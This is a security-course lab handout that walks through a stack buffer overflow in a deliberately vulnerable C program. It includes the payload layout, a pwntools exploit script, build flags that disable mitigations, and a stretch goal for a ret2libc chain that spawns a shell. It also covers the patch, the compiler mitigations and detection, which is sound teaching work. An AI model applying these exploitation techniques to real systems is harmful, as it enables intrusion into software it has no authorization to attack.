# Lab 04.1: Stack buffer overflow → function-pointer overwrite → win()

**Difficulty:** Medium · **Time:** 2-3 hours · **Language:** C + Python

## Goal

Overflow a 64-byte stack buffer to overwrite an adjacent function pointer in a struct and redirect execution to `win()`, a function the program never calls. Then patch the code (bounds check) and rebuild with the standard mitigations (canary, PIE/ASLR, NX, RELRO, FORTIFY) and watch the exploit fail.

The exploit is **deterministic** in this container: the binary is built `-no-pie`, so `win()` lives at a fixed virtual address, and the program prints it. We overwrite a *function pointer in the struct* rather than the saved return address: it needs no ROP and no stack address, which keeps the lab robust.

```
labs/stack-overflow/
├── vulnerable/vuln.c   length-prefixed read into buf[64]; struct also holds handler()
├── patched/vuln.c      same, with a bounds check; built with all mitigations
├── exploit/exploit.py  reads win() from output, sends [len][64*A][&win]
└── test.sh
```

## Background: the frame and the calling convention

x86-64 System V: the first six integer/pointer arguments go in `rdi, rsi, rdx, rcx, r8, r9`; the return value in `rax`; the stack is 16-byte aligned at a `call`; `call` pushes the 8-byte return address; the callee usually pushes `rbp`. Locals live below that. Our struct is laid out `buf[64]` then `handler` (higher address), so writing past `buf` reaches `handler` first.

```
 high ┌───────────────────────┐
      │ saved return address  │
      │ saved rbp             │
      │ r.handler (8 bytes)   │ ◀── overwrite target (&win)
      │ r.buf[63..0]          │ ◀── overflow starts at buf[0], writes upward
 low  └───────────────────────┘
```

## Setup

```bash
cd modules/04-memory-corruption/labs/stack-overflow
gcc -O0 -g -fno-stack-protector -no-pie -o /tmp/vuln vulnerable/vuln.c
```

## Steps

1. **Run it normally:** `printf '\x04\x00\x00\x00AAAA' | /tmp/vuln`. Note the handler address printed.
2. **Find the offset.** The buffer is 64 bytes and the pointer is immediately after, so 64 bytes of filler then 8 bytes of address. (In a real target you'd find this with a cyclic pattern: `pwntools cyclic 200`, crash, read the fault address, `cyclic -l`.)
3. **Build the payload.** `[len=72][64 'A'][8-byte &win]`. Run `python3 exploit/exploit.py /tmp/vuln`.
4. **Watch control flow with gdb:** `gdb /tmp/vuln`, `break read_record`, `run < payload`, step to the `call` through `r.handler`, confirm it jumps to `win`.
5. **Rebuild patched and with mitigations** (test.sh does this) and run the exploit against it.
6. `bash test.sh`.

## Hints

<details><summary>Hint 1: why overwrite a function pointer instead of the return address?</summary>

Both work. The saved return address is farther up (past the saved rbp) and, with a stack canary, you'd have to leak and preserve the canary first. The adjacent function pointer is right after the buffer and is used before the function returns, so you reach it without defeating the canary. It's the cleanest way to see control-flow hijacking.
</details>

<details><summary>Hint 2: endianness and null bytes</summary>

x86-64 is little-endian: address `0x401270` is bytes `70 12 40 00 00 00 00 00`. The trailing zero bytes are fine here because we send a fixed-length record (no NUL terminator needed), unlike `strcpy`-based overflows where a NUL in the address truncates the copy.
</details>

<details><summary>Hint 3: using pwntools (optional)</summary>

```python
from pwn import *
context.arch = 'amd64'
io = process('/tmp/vuln')
win = int(io.recvline_contains(b'win() is at').split()[-1], 16)
io.send(p32(72) + b'A'*64 + p64(win))
print(io.recvall(timeout=2))
```
</details>

## Solution

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Show</summary>

Exploit payload: `struct.pack("<I", 72) + b"A"*64 + struct.pack("<Q", win_addr)`.

Patch:
```c
if (len > sizeof r.buf) { /* refuse */ return; }
size_t got = fread(r.buf, 1, len, stdin);   // bounded
```
</details>

## Why the patch works

The source fix makes the overflow impossible: no write ever exceeds `sizeof r.buf`, so the adjacent pointer is never touched. The compile-time mitigations are independent layers that would each stop or detect a *different* overflow:
- **Stack canary** (`-fstack-protector-strong`): a random value between locals and the saved return address, checked before return; a linear overflow that reaches the return address trips `__stack_chk_fail`. (It does *not* protect the struct's function pointer below it, which is why the source fix matters.)
- **NX/DEP:** the stack is not executable, so you can't just jump to shellcode on the stack; you need code-reuse (ret2libc/ROP).
- **PIE + ASLR:** `win()` and libphave random base addresses each run, so a hardcoded address fails; you need an info leak first.
- **RELRO + BIND_NOW:** the GOT is read-only after startup, removing one common overwrite target.
- **_FORTIFY_SOURCE=2:** adds compile-time and runtime bounds checks to `memcpy`, `sprintf`, etc. where sizes are known.

**What the patch does NOT cover:** logic bugs, overflows the compiler can't bound-check, and the fact that mitigations are probabilistic or bypassable (canary leaks, ASLR leaks, partial overwrites). The real fix is memory safety.

## Detection idea

- **Build/CI:** require `-fstack-protector-strong -D_FORTIFY_SOURCE=2 -fPIE -pie -Wl,-z,relro,-z,now`, and `-Wall -Wextra -Werror=format-security`; run `checksec` on artifacts and fail if a mitigation is missing.
- **Testing:** build a parallel binary with AddressSanitizer and fuzz the parser (libFuzzer/AFL++). ASan turns this overflow into an immediate, located crash.
- **Runtime/prod:** crashes in `__stack_chk_fail`, glibc `*** buffer overflow detected ***`, repeated SIGSEGVs at the same site (exploit attempts), and CFI/CET violations.

## Stretch goals

1. Overwrite the **saved return address** instead, with the canary disabled, and jump to `win`. Then enable the canary and see it abort.
2. Build a tiny **ret2libc** chain (no `win`): set `rdi` to a `"/bin/sh"` string via a `pop rdi; ret` gadget, then return into `system`. Use `-no-pie` and disable ASLR (`setarch -R`) for determinism; note which address leak you'd need with ASLR on.
3. Reproduce with **pwntools** and compare ergonomics.
4. Read the disassembly (`objdump -d`) around `read_record` and identify exactly where `buf` and `handler` sit relative to `rbp`.
